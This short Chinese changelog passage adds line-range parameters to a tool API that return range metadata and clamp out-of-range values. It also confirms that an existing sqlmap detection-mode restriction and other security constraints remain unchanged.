- 新增 `start?:int(1-based)`、`end?:int`。只回该行段，返回新增 `{start,end,totalLines,truncated}`；越界自动 clamp。

> 红线保留：本次不触及 F9 sqlmap 检测模式限制、不删任何已有方法、不改变安全约束。
